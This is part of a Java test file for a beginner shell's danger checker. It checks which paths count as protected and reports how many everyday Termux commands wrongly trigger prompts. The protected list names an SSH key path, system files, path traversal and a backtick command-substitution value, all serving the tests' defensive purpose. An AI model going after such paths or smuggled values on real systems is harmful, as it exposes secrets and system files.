            "/data/data/com.termux/files/usr/bin/ls", "/data", "/data/x", "/system/bin", "/etc/hosts", "/usr/bin",
            "/", "/proc/self", "$UNKNOWN/x", "$HOME/.ssh/k", "/data/data/com.termux/files/home/.bashrc",
            "~root/x", "../../../x", "*", "a?", "`x`", "~+/x"};
        for (String p : yes) assertTrue("protected: " + p, BabyActionCatalog.isProtectedPlace(p));
        String[] no = {"a", "a/b.txt", "~/notes", "~/", "~", "$HOME/notes", "$HOME", "./a", "../a", "../../a",
            "~/storage/downloads", "/sdcard/Download", "/storage/emulated/0/x", "/dev/null", "notes/log.txt",
            "/data/data/com.termux/files/home/notes", "/data/data/com.termux/files/home", ""};
        for (String p : no) assertFalse("not protected: " + p, BabyActionCatalog.isProtectedPlace(p));
    }

    // ---- everyday beginner commands stay calm (false-positive rate) --------------

    /** Everyday commands a beginner types or pastes. None may ask. */
    static final String[] EVERYDAY = {
        "ls", "ls -la", "ls -lh ~/storage/downloads", "cd notes", "cd ..", "cd ~", "cd", "pwd",
        "cat notes.txt", "cat ~/.bashrc", "less README.md", "head -n 5 notes.txt", "tail -n 20 log.txt",
        "echo hi", "echo hi >> notes.txt", "echo hi > a.txt", "echo \"hello; world\" >> notes.txt",
        "printf 'x\\n' >> a.txt", "grep -E \"a|b\" f", "grep -rn TODO .", "git status", "git add .",
        "git commit -m \"x; y\"", "git commit -m 'fix: handle a | b'", "git push", "git pull",
        "git clone https://github.com/user/repo", "git log --oneline -5", "git diff",
        "git config --global user.name \"Hanako\"", "git config --global user.email me@example.com",
        "python a.py", "python3 hello.py", "python3 -m http.server", "python3 --version",
        "pkg install python", "pkg install -y git", "pkg update && pkg upgrade -y", "pkg search python",
        "pip install requests", "pip install -r requirements.txt", "pip list", "npm install", "npm run dev",
        "node app.js", "nano notes.txt", "nano ~/.bashrc", "vim main.py", "mkdir d", "mkdir -p a/b/c",
        "touch f", "ls | grep x", "ps aux | grep python", "cp a b", "cp -r dir backup", "mv a b",
        "mv old.txt new.txt", "cp a.txt ~/storage/downloads/", "ln -s a b", "chmod +x script.sh",
        "./script.sh", "bash script.sh", "curl https://example.com", "curl -O https://example.com/a.txt",
        "wget https://example.com/a.txt", "unzip a.zip", "tar -xzf a.tar.gz", "tar -czf backup.tgz notes",
        "find . -name \"*.py\"", /* Round 7: source asks, see the Round 7 table */ "export PATH=$PATH:~/bin", "df -h", "du -sh *",
        "whoami", "date", "uname -a", "termux-setup-storage", "history | grep pkg", "clear", "exit",
        "mkdir proj && cd proj", "git clone https://github.com/user/repo && cd repo",
        /* Round 7: for loops ask, see the Round 7 table */ "ping -c 3 example.com", "ssh user@host", "gcc hello.c -o hello && ./hello",
        "sort a.txt | uniq -c | head", "wc -l notes.txt", "man ls", "which python3", "alias ll='ls -la'"
    };

    @Test
    public void everydayBeginnerCommands_stayCalm_andReportFalsePositiveRate() {
        int asked = 0;
        List<String> askedList = new ArrayList<>();
        for (String c : EVERYDAY) {
            String d = BabyActionCatalog.assessDanger(c, defaults);
            String n = BabyActionCatalog.assessDanger(c, none);
            if (d != null || n != null) {
                asked++;
                askedList.add(c + " -> " + d + " / " + n);
            }
        }
        System.out.println("R5 everyday false positives: " + asked + " of " + EVERYDAY.length
            + " " + askedList);
        assertTrue("at least 60 everyday commands", EVERYDAY.length >= 60);
        // `alias ll=...` asks by an older rule (alias definitions); it is the only expected one.
        List<String> unexpected = new ArrayList<>();
        for (String s : askedList) {
            if (!s.startsWith("alias ll=")) unexpected.add(s);
        }
        assertEquals("unexpected prompts: " + unexpected, 0, unexpected.size());
    }
}
